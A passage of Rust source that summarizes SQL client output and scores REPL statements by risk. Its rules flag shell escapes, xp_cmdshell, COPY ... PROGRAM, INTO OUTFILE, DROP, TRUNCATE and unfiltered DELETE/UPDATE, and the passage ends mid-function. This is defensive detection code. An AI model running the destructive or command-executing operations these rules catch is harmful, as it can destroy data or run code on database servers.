/// `3 rows in set (0.01 sec)`, `Query OK, 2 rows affected (0.02 sec)`, `(5 rows)`,
/// `4 rows selected.`, `Empty set (0.00 sec)`, `Elapsed: 00:00:00.01`.
pub fn summarize_statement_result(output_plain: &str) -> Option<(Option<u64>, Option<String>)> {
    let mut rows: Option<u64> = None;
    let mut elapsed: Option<String> = None;

    for raw in output_plain.lines() {
        let t = raw.trim();
        if t.is_empty() {
            continue;
        }
        let lower = t.to_ascii_lowercase();

        if let Some((n, rest)) = leading_u64(t) {
            let rest_l = rest.trim_start().to_ascii_lowercase();
            if rest_l.starts_with("rows in set") || rest_l.starts_with("row in set") {
                rows = Some(n);
                if let Some(e) = paren_elapsed(t).or_else(|| elapsed_after_marker(t)) {
                    elapsed = Some(e);
                }
                continue;
            }
            let row_words = [
                "rows selected", "row selected", "rows created", "row created", "rows updated",
                "row updated", "rows deleted", "row deleted", "rows merged", "row merged",
                "rows affected", "row affected", "rows inserted", "row inserted",
            ];
            if row_words.iter().any(|w| rest_l.starts_with(w)) {
                rows = Some(n);
                if let Some(e) = paren_elapsed(t).or_else(|| elapsed_after_marker(t)) {
                    elapsed = Some(e);
                }
                continue;
            }
        }
        if let Some(rest) = t.strip_prefix("Query OK,") {
            if let Some((n, after)) = leading_u64(rest.trim_start()) {
                if after.trim_start().starts_with("row") {
                    rows = Some(n);
                }
            }
            if let Some(e) = paren_elapsed(t) {
                elapsed = Some(e);
            }
            continue;
        }
        if t.starts_with("Empty set") {
            rows = Some(0);
            if let Some(e) = paren_elapsed(t) {
                elapsed = Some(e);
            }
            continue;
        }
        if lower == "no rows selected" {
            rows = Some(0);
            continue;
        }
        if t.starts_with('(') && t.ends_with(')') {
            let inner = &t[1..t.len() - 1];
            if let Some((n, rest)) = leading_u64(inner) {
                let rest_l = rest.trim().to_ascii_lowercase();
                if matches!(rest_l.as_str(), "rows" | "row" | "rows affected" | "row affected") {
                    rows = Some(n);
                    continue;
                }
            }
        }
        if t.starts_with("Elapsed:") {
            if let Some(e) = elapsed_after_marker(t) {
                elapsed = Some(e);
            }
            continue;
        }
        if let Some(rest) = t.strip_prefix("Time:") {
            let v = rest.trim();
            if v.chars().next().map(|c| c.is_ascii_digit()).unwrap_or(false)
                && (v.contains("ms") || v.ends_with('s'))
            {
                let short = v.split(" (").next().unwrap_or(v).trim();
                elapsed = Some(short.to_string());
            }
            continue;
        }
        // psql command tags: `UPDATE 3`, `DELETE 2`, `INSERT 0 1`, `SELECT 5`, `COPY 10`
        let words: Vec<&str> = t.split_whitespace().collect();
        match words.as_slice() {
            [tag, n] if matches!(*tag, "UPDATE" | "DELETE" | "SELECT" | "COPY" | "MERGE" | "MOVE" | "FETCH") => {
                if let Ok(v) = n.parse::<u64>() {
                    rows = Some(v);
                }
            }
            ["INSERT", oid, n] if oid.chars().all(|c| c.is_ascii_digit()) => {
                if let Ok(v) = n.parse::<u64>() {
                    rows = Some(v);
                }
            }
            _ => {}
        }
    }

    if rows.is_none() && elapsed.is_none() {
        None
    } else {
        Some((rows, elapsed))
    }
}

// =====================================================================================
// Statement risk assessment
// =====================================================================================

type Risk = (RiskLevel, Option<String>);

fn safe() -> Risk {
    (RiskLevel::Safe, None)
}

fn warn(reason: impl Into<String>) -> Risk {
    (RiskLevel::Warning, Some(reason.into()))
}

fn crit(reason: impl Into<String>) -> Risk {
    (RiskLevel::Critical, Some(reason.into()))
}

/// Keeps the higher of two risks (the first one wins on ties so the earliest reason is kept).
fn max_risk(a: Risk, b: Risk) -> Risk {
    if b.0 > a.0 { b } else { a }
}

/// Evaluates a host command reached through a REPL shell escape (minimum Warning).
fn shell_escape_risk(client: &str, inner: &str) -> Risk {
    let inner = inner.trim();
    if inner.is_empty() {
        return warn(format!("{} shell escape opens an interactive host shell", client));
    }
    let (level, reason) = AiEngine::assess_risk(inner);
    let level = if level > RiskLevel::Warning { level } else { RiskLevel::Warning };
    let detail = reason.map(|r| format!(" ({})", r)).unwrap_or_default();
    (
        level,
        Some(format!("{} shell escape executes host command `{}`{}", client, inner, detail)),
    )
}

/// Assesses the risk of a statement (or several statements) sent into a REPL of `dialect`.
/// Multi-statement input is split on top-level separators and the maximum risk is returned.
pub fn assess_statement_risk(dialect: ReplDialect, stmt: &str) -> (RiskLevel, Option<String>) {
    if stmt.trim().is_empty() {
        return safe();
    }
    match dialect {
        d if d.is_sql() => assess_sql_risk(d, stmt),
        ReplDialect::Redis => assess_redis_risk(stmt),
        ReplDialect::Mongo => assess_mongo_risk(stmt),
        ReplDialect::Python | ReplDialect::Node => assess_script_risk(stmt),
        _ => AiEngine::assess_risk(stmt),
    }
}

// ------------------------------- SQL splitting ---------------------------------------

fn dollar_quotes_enabled(d: ReplDialect) -> bool {
    matches!(d, ReplDialect::Postgres | ReplDialect::DuckDb)
}

/// Reads a quoted literal starting at `i` (which holds the quote char). Returns the index just
/// past the closing quote (or `chars.len()` if unterminated).
fn skip_quoted(chars: &[char], i: usize, backslash_escapes: bool) -> usize {
    let q = chars[i];
    let mut j = i + 1;
    while j < chars.len() {
        let c = chars[j];
        if backslash_escapes && c == '\\' && q != '`' {
            j += 2;
            continue;
        }
        if c == q {
            if j + 1 < chars.len() && chars[j + 1] == q {
                j += 2;
                continue;
            }
            return j + 1;
        }
        j += 1;
    }
    chars.len()
}

/// If a PostgreSQL dollar-quote tag starts at `i`, returns `(tag_len, end_index_after_close)`.
fn parse_dollar_quote(chars: &[char], i: usize) -> Option<(usize, usize)> {
    let mut j = i + 1;
    if j < chars.len() && chars[j].is_ascii_digit() {
        return None;
    }
    while j < chars.len() && (chars[j].is_alphanumeric() || chars[j] == '_') {
        j += 1;
    }
    if j >= chars.len() || chars[j] != '$' {
        return None;
    }
    let tag: Vec<char> = chars[i..=j].to_vec();
    let tag_len = tag.len();
    let mut k = j + 1;
    while k + tag_len <= chars.len() {
        if chars[k..k + tag_len] == tag[..] {
            return Some((tag_len, k + tag_len));
        }
        k += 1;
    }
    Some((tag_len, chars.len()))
}

const MYSQL_CLIENT_COMMANDS: &[&str] = &[
    "use", "source", "system", "exit", "quit", "status", "help", "connect", "tee", "notee", "pager",
    "nopager", "prompt", "rehash", "warnings", "nowarnings", "charset", "delimiter", "edit", "ego",
    "print", "resetconnection", "query_attributes", "clear",
];

const SQLPLUS_COMMANDS: &[&str] = &[
    "set", "show", "sho", "desc", "describe", "col", "column", "spool", "spo", "prompt", "pro",
    "host", "ho", "start", "sta", "define", "def", "undefine", "undef", "ttitle", "btitle", "break",
    "bre", "compute", "comp", "clear", "cl", "connect", "conn", "disconnect", "disc", "exit", "quit",
    "whenever", "variable", "var", "print", "exec", "execute", "pause", "accept", "acc", "rem",
    "remark", "timing", "startup", "shutdown", "recover", "archive", "password",
];

fn first_word_lower(line: &str) -> String {
    line.split(|c: char| c.is_whitespace() || c == ';')
        .next()
        .unwrap_or("")
        .to_ascii_lowercase()
}

/// Line-oriented client commands that are complete without a `;` terminator.
fn is_line_command(dialect: ReplDialect, line: &str) -> bool {
    if line.is_empty() {
        return false;
    }
    match dialect {
        ReplDialect::Postgres => line.starts_with('\\'),
        ReplDialect::MySql => {
            line.starts_with('\\') || MYSQL_CLIENT_COMMANDS.contains(&first_word_lower(line).as_str())
        }
        ReplDialect::Sqlite | ReplDialect::DuckDb => line.starts_with('.'),
        ReplDialect::SqlServer => line.starts_with(':') || is_sqlcmd_go(line),
        ReplDialect::Oracle => {
            line == "/"
                || line.starts_with('@')
                || line.starts_with('!')
                || line.starts_with('$')
                || SQLPLUS_COMMANDS.contains(&first_word_lower(line).as_str())
        }
        _ => line.starts_with('\\'),
    }
}

fn is_sqlcmd_go(line: &str) -> bool {
    let mut it = line.split_whitespace();
    match it.next() {
        Some(w) if w.eq_ignore_ascii_case("go") => match it.next() {
            None => true,
            Some(n) => n.chars().all(|c| c.is_ascii_digit()) && it.next().is_none(),
        },
        _ => false,
    }
}

fn is_pure_separator(dialect: ReplDialect, line: &str) -> bool {
    (dialect == ReplDialect::Oracle && line == "/") || (dialect == ReplDialect::SqlServer && is_sqlcmd_go(line))
}

fn flush_stmt(buf: &mut String, out: &mut Vec<String>) {
    let t = buf.trim();
    if !t.is_empty() {
        out.push(t.to_string());
    }
    buf.clear();
}

/// Splits REPL input into statements on top-level `;` (outside quotes, dollar quotes and
/// comments), honoring line-oriented client commands (`\dt`, `.tables`, `GO`, `/`, sqlplus
/// commands) and stripping comments. MySQL `/*! ... */` executable comment bodies are kept.
fn split_sql_statements(dialect: ReplDialect, text: &str) -> Vec<String> {
    let chars: Vec<char> = text.chars().collect();
    let n = chars.len();
    let mut out: Vec<String> = Vec::new();
    let mut buf = String::new();
    let mut exec_comment = false;
    let backslash_escapes = dialect == ReplDialect::MySql;
    let mut i = 0;

    let line_end_from = |start: usize| -> usize {
        let mut e = start;
        while e < n && chars[e] != '\n' {
            e += 1;
        }
        e
    };

    while i < n {
        let c = chars[i];
        // sqlcmd `GO [n]` on its own line ends the current batch even when the batch buffer is non-empty
        if dialect == ReplDialect::SqlServer && (i == 0 || chars[i - 1] == '\n') {
            let end = line_end_from(i);
            let line: String = chars[i..end].iter().collect();
            if is_sqlcmd_go(line.trim()) {
                flush_stmt(&mut buf, &mut out);
                i = end;
                continue;
            }
        }
        if buf.trim().is_empty() && !c.is_whitespace() {
            let end = line_end_from(i);
            let line: String = chars[i..end].iter().collect();
            let lt = line.trim();
            if is_line_command(dialect, lt) {
                if !is_pure_separator(dialect, lt) {
                    let stmt = if lt.starts_with('\\') || lt.starts_with('!') || lt.starts_with('$') {
                        lt.to_string()
                    } else {
                        lt.trim_end_matches(';').trim().to_string()
                    };
                    out.push(stmt);
                }
                buf.clear();
                i = end;
                continue;
            }
        }
        match c {
            '\'' | '"' => {
                let end = skip_quoted(&chars, i, backslash_escapes);
                buf.extend(&chars[i..end]);
                i = end;
            }
            '`' if matches!(dialect, ReplDialect::MySql | ReplDialect::ClickHouse | ReplDialect::Sqlite) => {
                let end = skip_quoted(&chars, i, false);
                buf.extend(&chars[i..end]);
                i = end;
            }
            '$' if dollar_quotes_enabled(dialect) => {
                if let Some((_tag_len, end)) = parse_dollar_quote(&chars, i) {
                    buf.extend(&chars[i..end]);
                    i = end;
                } else {
                    buf.push(c);
                    i += 1;
                }
            }
            '-' if i + 1 < n && chars[i + 1] == '-' => {
                i = line_end_from(i);
            }
            '#' if dialect == ReplDialect::MySql => {
                i = line_end_from(i);
            }
            '/' if i + 1 < n && chars[i + 1] == '*' => {
                if dialect == ReplDialect::MySql && i + 2 < n && chars[i + 2] == '!' {
                    i += 3;
                    while i < n && chars[i].is_ascii_digit() {
                        i += 1;
                    }
                    exec_comment = true;
                    buf.push(' ');
                } else {
                    let mut j = i + 2;
                    while j + 1 < n && !(chars[j] == '*' && chars[j + 1] == '/') {
                        j += 1;
                    }
                    i = (j + 2).min(n);
                    buf.push(' ');
                }
            }
            '*' if exec_comment && i + 1 < n && chars[i + 1] == '/' => {
                exec_comment = false;
                i += 2;
                buf.push(' ');
            }
            ';' => {
                flush_stmt(&mut buf, &mut out);
                i += 1;
            }
            '\\' if matches!(dialect, ReplDialect::MySql | ReplDialect::Postgres | ReplDialect::Generic) => {
                let next = chars.get(i + 1).copied().unwrap_or(' ');
                let end = line_end_from(i);
                let meta: String = chars[i..end].iter().collect();
                let meta = meta.trim().to_string();
                if next == 'g' || next == 'G' {
                    // Query terminator (optionally with `\g file` / `\g |cmd` arguments)
                    flush_stmt(&mut buf, &mut out);
                    if dialect == ReplDialect::MySql {
                        // mysql: `\G` / `\g` end the statement; the rest of the line is the next statement
                        i += 2;
                        continue;
                    }
                    let word_len = meta[1..].chars().take_while(|c| c.is_ascii_alphabetic()).count();
                    if meta.len() > 1 + word_len && !meta[1 + word_len..].trim().is_empty() {
                        out.push(meta);
                    }
                } else {
                    // Mid-statement meta command executes immediately (e.g. `\! cmd`)
                    out.push(meta);
                }
                i = end;
            }
            _ => {
                buf.push(c);
                i += 1;
            }
        }
    }
    flush_stmt(&mut buf, &mut out);
    out
}

// ------------------------------- SQL tokenizer ---------------------------------------

#[derive(Debug, Clone, PartialEq)]
enum TokKind {
    Word(String),
    Punct(char),
    Str,
    Dollar(String),
}

#[derive(Debug, Clone)]
struct Tok {
    kind: TokKind,
    depth: i32,
    pos: usize,
}

fn tokenize_sql(dialect: ReplDialect, s: &str) -> Vec<Tok> {
    let chars: Vec<(usize, char)> = s.char_indices().collect();
    let plain: Vec<char> = chars.iter().map(|(_, c)| *c).collect();
    let n = plain.len();
    let mut toks = Vec::new();
    let mut depth = 0i32;
    let mut i = 0;
    let backslash_escapes = dialect == ReplDialect::MySql;
    while i < n {
        let c = plain[i];
        let pos = chars[i].0;
        if c.is_whitespace() {
            i += 1;
            continue;
        }
        if c == '\'' || c == '"' || (c == '`' && dialect != ReplDialect::Postgres) {
            i = skip_quoted(&plain, i, backslash_escapes && c != '`');
            toks.push(Tok { kind: TokKind::Str, depth, pos });
            continue;
        }
        if c == '$' && dollar_quotes_enabled(dialect) {
            if let Some((tag_len, end)) = parse_dollar_quote(&plain, i) {
                let body_start = (i + tag_len).min(end);
                let body_end = end.saturating_sub(tag_len).max(body_start);
                let body: String = plain[body_start..body_end].iter().collect();
                toks.push(Tok { kind: TokKind::Dollar(body), depth, pos });
                i = end;
                continue;
            }
        }
        if c.is_alphanumeric() || c == '_' || c == '@' || c == '$' || c == '#' {
            let start = i;
            while i < n && (plain[i].is_alphanumeric() || matches!(plain[i], '_' | '@' | '$' | '#')) {
                i += 1;
            }
            let w: String = plain[start..i].iter().collect::<String>().to_ascii_uppercase();
            toks.push(Tok { kind: TokKind::Word(w), depth, pos });
            continue;
        }
        if c == '(' {
            toks.push(Tok { kind: TokKind::Punct('('), depth, pos });
            depth += 1;
            i += 1;
            continue;
        }
        if c == ')' {
            depth -= 1;
            toks.push(Tok { kind: TokKind::Punct(')'), depth, pos });
            i += 1;
            continue;
        }
        toks.push(Tok { kind: TokKind::Punct(c), depth, pos });
        i += 1;
    }
    toks
}

fn word_at(toks: &[Tok], i: usize) -> Option<&str> {
    match toks.get(i).map(|t| &t.kind) {
        Some(TokKind::Word(w)) => Some(w.as_str()),
        _ => None,
    }
}

fn punct_at(toks: &[Tok], i: usize) -> Option<char> {
    match toks.get(i).map(|t| &t.kind) {
        Some(TokKind::Punct(c)) => Some(*c),
        _ => None,
    }
}

/// Previous token rendered as a short string (word or punctuation) for context checks.
fn prev_token(toks: &[Tok], i: usize) -> Option<String> {
    if i == 0 {
        return None;
    }
    match &toks[i - 1].kind {
        TokKind::Word(w) => Some(w.clone()),
        TokKind::Punct(c) => Some(c.to_string()),
        TokKind::Str => Some("'".to_string()),
        TokKind::Dollar(_) => Some("$".to_string()),
    }
}

/// Returns `true` if a `WHERE` exists inside the DML scope starting at token `i`
/// (same paren depth, until the scope closes), plus whether that WHERE is trivially true.
fn dml_scope_where(toks: &[Tok], i: usize) -> (bool, bool) {
    let d = toks[i].depth;
    let mut j = i + 1;
    while j < toks.len() && toks[j].depth >= d {
        if toks[j].depth == d && word_at(toks, j) == Some("WHERE") {
            // Trivial predicates: `WHERE 1=1`, `WHERE TRUE`, `WHERE 1`
            let a = word_at(toks, j + 1);
            let end_after = |k: usize| -> bool {
                k >= toks.len()
                    || toks[k].depth < d
                    || matches!(word_at(toks, k), Some("LIMIT" | "RETURNING" | "ORDER"))
            };
            let trivial = match a {
                Some("1") if punct_at(toks, j + 2) == Some('=') && word_at(toks, j + 3) == Some("1") => {
                    end_after(j + 4)
                }
                Some("TRUE") | Some("1") => end_after(j + 2),
                _ => false,
            };
            return (true, trivial);
        }
        j += 1;
    }
    (false, false)
}

const SQL_STATEMENT_STARTERS: &[&str] = &[
    "SELECT", "INSERT", "UPDATE", "DELETE", "WITH", "MERGE", "VALUES", "TABLE", "EXECUTE", "CREATE",
    "REPLACE", "DECLARE",
];

const SQLSERVER_READONLY_PROCS: &[&str] = &[
    "SP_WHO", "SP_WHO2", "SP_HELP", "SP_HELPDB", "SP_HELPTEXT", "SP_HELPINDEX", "SP_COLUMNS",
    "SP_TABLES", "SP_SPACEUSED", "SP_DATABASES", "SP_LOCK", "SP_HELPUSER", "SP_HELPLOGINS",
];

const PG_ADMIN_FUNCTIONS: &[&str] = &[
    "PG_TERMINATE_BACKEND", "PG_CANCEL_BACKEND", "PG_DROP_REPLICATION_SLOT", "LO_UNLINK",
    "PG_RELOAD_CONF", "PG_ROTATE_LOGFILE", "PG_PROMOTE", "PG_SWITCH_WAL", "PG_CREATE_RESTORE_POINT",
    "LO_EXPORT", "LO_IMPORT", "SETVAL",
];

const SQL_SAFE_FIRST_WORDS: &[&str] = &[
    "SELECT", "WITH", "SHOW", "DESC", "DESCRIBE", "EXPLAIN", "USE", "ROLLBACK", "SAVEPOINT", "RELEASE",
    "SET", "VALUES", "TABLE", "HELP", "STATUS", "LISTEN", "UNLISTEN", "FETCH", "CLOSE", "MOVE",
    "DEALLOCATE", "DISCARD", "RESET", "PREPARE", "EXISTS", "CHECK", "CHECKSUM", "PRINT", "UNLOCK",
    "SUMMARIZE", "FROM", "PIVOT", "UNPIVOT", "WATCH", "EXIT", "QUIT", "CLEAR", "CONNECT", "CONN",
    "SPOOL", "SPO", "COL", "COLUMN", "PROMPT", "PRO", "TTITLE", "BTITLE", "BREAK", "COMPUTE", "VARIABLE",
    "VAR", "PAUSE", "ACCEPT", "REM", "REMARK", "TIMING", "WHENEVER", "DEFINE", "DEF", "UNDEFINE",
    "DISCONNECT", "DISC", "SHO", "TEE", "NOTEE", "PAGER", "NOPAGER", "REHASH", "WARNINGS",
    "NOWARNINGS", "CHARSET", "DELIMITER", "EGO", "RESETCONNECTION", "EDIT", "QUERY_ATTRIBUTES",
    "ARCHIVE", "WAITFOR", "PRAGMA", "BEGIN", "START", "DECLARE",
];

/// Classifies a single SQL statement (comments already stripped by the splitter).
fn classify_sql_statement(dialect: ReplDialect, stmt: &str, nesting: usize) -> Risk {
    let s = stmt.trim();
    let s = if s.starts_with('\\') || s.starts_with('!') || s.starts_with('$') {
        s
    } else {
        s.trim_end_matches(';').trim()
    };
    if s.is_empty() {
        return safe();
    }

    // ---- Client meta commands -----------------------------------------------------
    if s.starts_with('\\') && matches!(dialect, ReplDialect::Postgres | ReplDialect::MySql | ReplDialect::Generic) {
        return classify_backslash(dialect, s);
    }
    if matches!(dialect, ReplDialect::Sqlite | ReplDialect::DuckDb) && s.starts_with('.') {
        return classify_dot_command(dialect, s);
    }
    if dialect == ReplDialect::SqlServer && s.starts_with(':') {
        let lower = s.to_ascii_lowercase();
        if let Some(rest) = lower.strip_prefix(":!!") {
            let _ = rest;
            return shell_escape_risk("sqlcmd", &s[3..]);
        }
        if lower.starts_with(":r ") || lower == ":r" {
            return warn("sqlcmd :r executes an external SQL script file");
        }
        return safe();
    }
    let first_lower = first_word_lower(s);
    let rest_after_first = s[first_lower.len().min(s.len())..].trim();
    if dialect == ReplDialect::Oracle {
        if let Some(inner) = s.strip_prefix('!').or_else(|| s.strip_prefix('$')) {
            return shell_escape_risk("SQL*Plus", inner);
        }
        match first_lower.as_str() {
            "host" | "ho" => return shell_escape_risk("SQL*Plus", rest_after_first),
            "exit" | "quit" => {
                return warn("SQL*Plus EXIT/QUIT commits any pending transaction by default before disconnecting");
            }
            "startup" | "recover" => return warn("Changes the database instance state"),
            "shutdown" => return crit("SHUTDOWN stops the database instance and disconnects every client"),
            "password" => return warn("Changes a database account password"),
            _ => {}
        }
        if s.starts_with('@') {
            return warn("Runs an external SQL*Plus script file");
        }
        if matches!(first_lower.as_str(), "start" | "sta") {
            return warn("Runs an external SQL*Plus script file");
        }
    }
    if dialect == ReplDialect::MySql {
        match first_lower.as_str() {
            "system" => return shell_escape_risk("mysql", rest_after_first),
            "pager" if !rest_after_first.is_empty() => {
                return shell_escape_risk("mysql pager", rest_after_first);
            }
            "source" => return warn("Executes an external SQL script file"),
            _ => {}
        }
    }

    let toks = tokenize_sql(dialect, s);
    let first_idx = match toks.iter().position(|t| matches!(t.kind, TokKind::Word(_))) {
        Some(i) => i,
        None => return safe(),
    };
    let first = word_at(&toks, first_idx).unwrap_or("").to_string();
    let second = word_at(&toks, first_idx + 1).unwrap_or("").to_string();
    let third = word_at(&toks, first_idx + 2).unwrap_or("").to_string();

    // ---- EXPLAIN ANALYZE executes the inner statement --------------------------------
    if matches!(first.as_str(), "EXPLAIN" | "DESC" | "DESCRIBE") {
        let mut has_analyze = false;
        let mut inner_pos: Option<usize> = None;
        for (k, t) in toks.iter().enumerate().skip(first_idx + 1) {
            if let TokKind::Word(w) = &t.kind {
                if (w == "ANALYZE" || w == "ANALYSE")
                    && !matches!(word_at(&toks, k + 1), Some("FALSE" | "OFF" | "0"))
                {
                    has_analyze = true;
                }
                if SQL_STATEMENT_STARTERS.contains(&w.as_str()) && t.depth == toks[first_idx].depth {
                    inner_pos = Some(t.pos);
                    break;
                }
            }
        }
        if has_analyze {
            if let Some(p) = inner_pos {
                if nesting < 4 {
                    let (lvl, reason) = classify_sql_statement(dialect, &s[p..], nesting + 1);
                    let reason = reason.map(|r| format!("EXPLAIN ANALYZE really executes the statement: {}", r));
                    return (lvl, reason);
                }
            }
            return warn("EXPLAIN ANALYZE executes the analyzed statement");
        }
        return safe();
    }

    let mut acc = safe();

    // ---- PostgreSQL anonymous code block ---------------------------------------------
    if first == "DO" && dialect != ReplDialect::Redis {
        acc = max_risk(acc, warn("Anonymous code block (DO) can run arbitrary procedural code"));
        if nesting < 4 {
            for t in &toks {
                if let TokKind::Dollar(body) = &t.kind {
                    for inner in split_sql_statements(dialect, body) {
                        acc = max_risk(acc, classify_sql_statement(dialect, &inner, nesting + 1));
                    }
                }
            }
        }
    }

    let is_grant_like = matches!(first.as_str(), "GRANT" | "REVOKE" | "DENY");

    for i in 0..toks.len() {
        let w = match word_at(&toks, i) {
            Some(w) => w,
            None => continue,
        };
        let next_word = word_at(&toks, i + 1);
        let next_is_paren = punct_at(&toks, i + 1) == Some('(');
        let prev = prev_token(&toks, i);
        let prev_s = prev.as_deref().unwrap_or("");

        match w {
            "DROP" if !is_grant_like && prev_s != "," => {
                let mut obj = next_word.unwrap_or("");
                let mut temporary = false;
                if matches!(obj, "TEMPORARY" | "TEMP") {
                    temporary = true;
                    obj = word_at(&toks, i + 2).unwrap_or("");
                }
                match obj {
                    "TABLE" if temporary => acc = max_risk(acc, warn("Dropping a temporary table")),
                    "DATABASE" | "SCHEMA" | "TABLE" | "USER" | "ROLE" | "TABLESPACE" | "OWNED" | "LOGIN"
                    | "KEYSPACE" => {
                        acc = max_risk(
                            acc,
                            crit(format!("DROP {} permanently destroys the object and its data", obj)),
                        );
                    }
                    "PARTITION" | "SUBPARTITION" => {
                        acc = max_risk(acc, crit("Dropping a partition permanently deletes its rows"));
                    }
                    _ => {
                        acc = max_risk(acc, warn(format!("DROP {} removes a database object", obj)));
                    }
                }
            }
            "TRUNCATE" if !next_is_paren => {
                if i == first_idx || matches!(next_word, Some("PARTITION" | "SUBPARTITION")) {
                    acc = max_risk(acc, crit("TRUNCATE permanently removes all rows"));
                }
            }
            "DELETE" if !next_is_paren && !is_grant_like => {
                let excluded = matches!(
                    prev_s,
                    "ON" | "AFTER" | "BEFORE" | "OF" | "OR" | "INSTEAD" | "GRANT" | "REVOKE" | "," | "THEN"
                        | "FOR"
                );
                if !excluded {
                    let (has_where, trivial) = dml_scope_where(&toks, i);
                    if !has_where {
                        acc = max_risk(acc, crit("DELETE without WHERE removes every row of the table"));
                    } else if trivial {
                        acc = max_risk(acc, crit("DELETE with an always-true WHERE removes every row"));
                    } else {
                        acc = max_risk(acc, warn("DELETE modifies persisted rows"));
                    }
                }
            }
            "UPDATE" if !next_is_paren && !is_grant_like => {
                let excluded = matches!(
                    prev_s,
                    "ON" | "FOR" | "OF" | "KEY" | "GRANT" | "REVOKE" | "," | "BEFORE" | "AFTER" | "OR"
                        | "INSTEAD" | "DO" | "THEN" | "NO"
                );
                if !excluded {
                    let (has_where, trivial) = dml_scope_where(&toks, i);
                    if !has_where {
                        acc = max_risk(acc, crit("UPDATE without WHERE rewrites every row of the table"));
                    } else if trivial {
                        acc = max_risk(acc, crit("UPDATE with an always-true WHERE rewrites every row"));
                    } else {
                        acc = max_risk(acc, warn("UPDATE modifies persisted rows"));
                    }
                }
            }
            "INTO" => match next_word {
                Some("OUTFILE") | Some("DUMPFILE") => {
                    acc = max_risk(acc, crit("SELECT ... INTO OUTFILE/DUMPFILE writes files on the database server"));
                }
                Some(nw)
                    if matches!(first.as_str(), "SELECT" | "WITH")
                        && !nw.starts_with('@')
                        && !matches!(
                            prev_s,
                            "INSERT" | "REPLACE" | "MERGE" | "IGNORE" | "OVERWRITE" | "DELAYED"
                                | "LOW_PRIORITY" | "HIGH_PRIORITY"
                        ) =>
                {
                    acc = max_risk(acc, warn("SELECT INTO creates a new table"));
                }
                _ => {}
            },
            "INSERT" if !is_grant_like => {
                let excluded = matches!(prev_s, "ON" | "AFTER" | "BEFORE" | "OF" | "OR" | "INSTEAD" | "GRANT" | ",");
                if !excluded && (i == first_idx || matches!(next_word, Some("INTO" | "OVERWRITE"))) {
                    acc = max_risk(acc, warn("INSERT modifies persisted data"));
                }
            }
            "REPLACE" if !next_is_paren && prev_s != "OR" => {
                if i == first_idx || next_word == Some("INTO") {
                    acc = max_risk(acc, warn("REPLACE overwrites persisted rows"));
                }
            }
            "MERGE" | "UPSERT" if i == first_idx => {
                acc = max_risk(acc, warn(format!("{} modifies persisted data", w)));
            }
            "XP_CMDSHELL" | "SYS_EXEC" | "SYS_EVAL" => {
                acc = max_risk(acc, crit(format!("{} executes operating system commands on the database server", w)));
            }
            "FOR" if matches!(next_word, Some("UPDATE" | "SHARE" | "NO" | "KEY")) && !is_grant_like => {
                acc = max_risk(acc, warn("SELECT ... FOR UPDATE/SHARE takes row locks"));
            }
            "LOCK" if next_word == Some("IN") && word_at(&toks, i + 2) == Some("SHARE") => {
                acc = max_risk(acc, warn("LOCK IN SHARE MODE takes row locks"));
            }
            _ => {}
        }
        if PG_ADMIN_FUNCTIONS.contains(&w) {
            acc = max_risk(acc, warn(format!("{} is an administrative function with side effects", w.to_ascii_lowercase())));
        }
    }

    // ---- First-keyword driven rules ----------------------------------------------------
    match first.as_str() {
        "TRUNCATE" => {}
        "LOAD" => {
            if matches!(second.as_str(), "DATA" | "XML") {
                acc = max_risk(acc, crit("LOAD DATA imports server/client files into tables"));
            } else {
                acc = max_risk(acc, warn("LOAD installs or loads an extension / module"));
            }
        }
        "COPY" => {
            let has_program = toks.iter().any(|t| matches!(&t.kind, TokKind::Word(w) if w == "PROGRAM"));
            if has_program {
                acc = max_risk(acc, crit("COPY ... PROGRAM executes a shell command on the database server"));
            } else {
                let to_idx = toks.iter().position(|t| t.depth == 0 && matches!(&t.kind, TokKind::Word(w) if w == "TO"));
                let from_idx = toks.iter().position(|t| t.depth == 0 && matches!(&t.kind, TokKind::Word(w) if w == "FROM"));
                match (from_idx, to_idx) {
                    (Some(_), _) => acc = max_risk(acc, warn("COPY FROM bulk-loads data into a table")),
                    (None, Some(t)) => {
                        if word_at(&toks, t + 1) != Some("STDOUT") {
                            acc = max_risk(acc, warn("COPY TO writes a file on the database server"));
                        }
                    }
                    _ => acc = max_risk(acc, warn("COPY moves bulk data")),
                }
            }
        }
        "SHUTDOWN" => acc = max_risk(acc, crit("SHUTDOWN stops the database server")),
        "SYSTEM" => {
            if matches!(second.as_str(), "SHUTDOWN" | "KILL") {
                acc = max_risk(acc, crit("SYSTEM SHUTDOWN/KILL stops the database server"));
            } else {
                acc = max_risk(acc, warn("SYSTEM statement changes server runtime state"));
            }
        }
        "ALTER" => {
            if second == "SYSTEM" && matches!(third.as_str(), "KILL" | "SHUTDOWN" | "DISCONNECT") {
                acc = max_risk(acc, crit("ALTER SYSTEM KILL/SHUTDOWN/DISCONNECT terminates sessions or the instance"));
            } else {
                acc = max_risk(acc, warn("ALTER changes database schema or configuration"));
            }
        }
        "CREATE" | "RENAME" | "COMMENT" => {
            acc = max_risk(acc, warn(format!("{} changes the database schema", first)));
        }
        "GRANT" | "REVOKE" | "DENY" => acc = max_risk(acc, warn("Modifies database privileges")),
        "SET" => {
            if matches!(second.as_str(), "GLOBAL" | "PERSIST" | "PERSIST_ONLY")
                || second.starts_with("@@GLOBAL")
                || second.starts_with("@@PERSIST")
            {
                acc = max_risk(acc, warn("SET GLOBAL/PERSIST changes server-wide configuration"));
            } else if second == "PASSWORD" {
                acc = max_risk(acc, warn("SET PASSWORD changes account credentials"));
            }
        }
        "KILL" => acc = max_risk(acc, warn("KILL terminates a running session or query")),
        "COMMIT" => acc = max_risk(acc, warn("COMMIT finalizes the current transaction")),
        "END" if dialect == ReplDialect::Postgres && (second.is_empty() || matches!(second.as_str(), "WORK" | "TRANSACTION")) => {
            acc = max_risk(acc, warn("END commits the current transaction"));
        }
        "LOCK" => acc = max_risk(acc, warn("LOCK TABLE blocks other sessions")),
        "FLUSH" => acc = max_risk(acc, warn("FLUSH reloads server caches or takes global locks")),
        "CALL" | "EXEC" | "EXECUTE" => {
            let target = word_at(&toks, first_idx + 1).unwrap_or("");
            if !(dialect == ReplDialect::SqlServer && SQLSERVER_READONLY_PROCS.contains(&target)) {
                acc = max_risk(acc, warn("Calling a procedure / prepared statement may modify data"));
            }
        }
        f if dialect == ReplDialect::SqlServer && f.starts_with("SP_") => {
            if !SQLSERVER_READONLY_PROCS.contains(&f) {
                acc = max_risk(acc, warn("Calling a system stored procedure may modify server state"));
            }
        }
        "BEGIN" => {
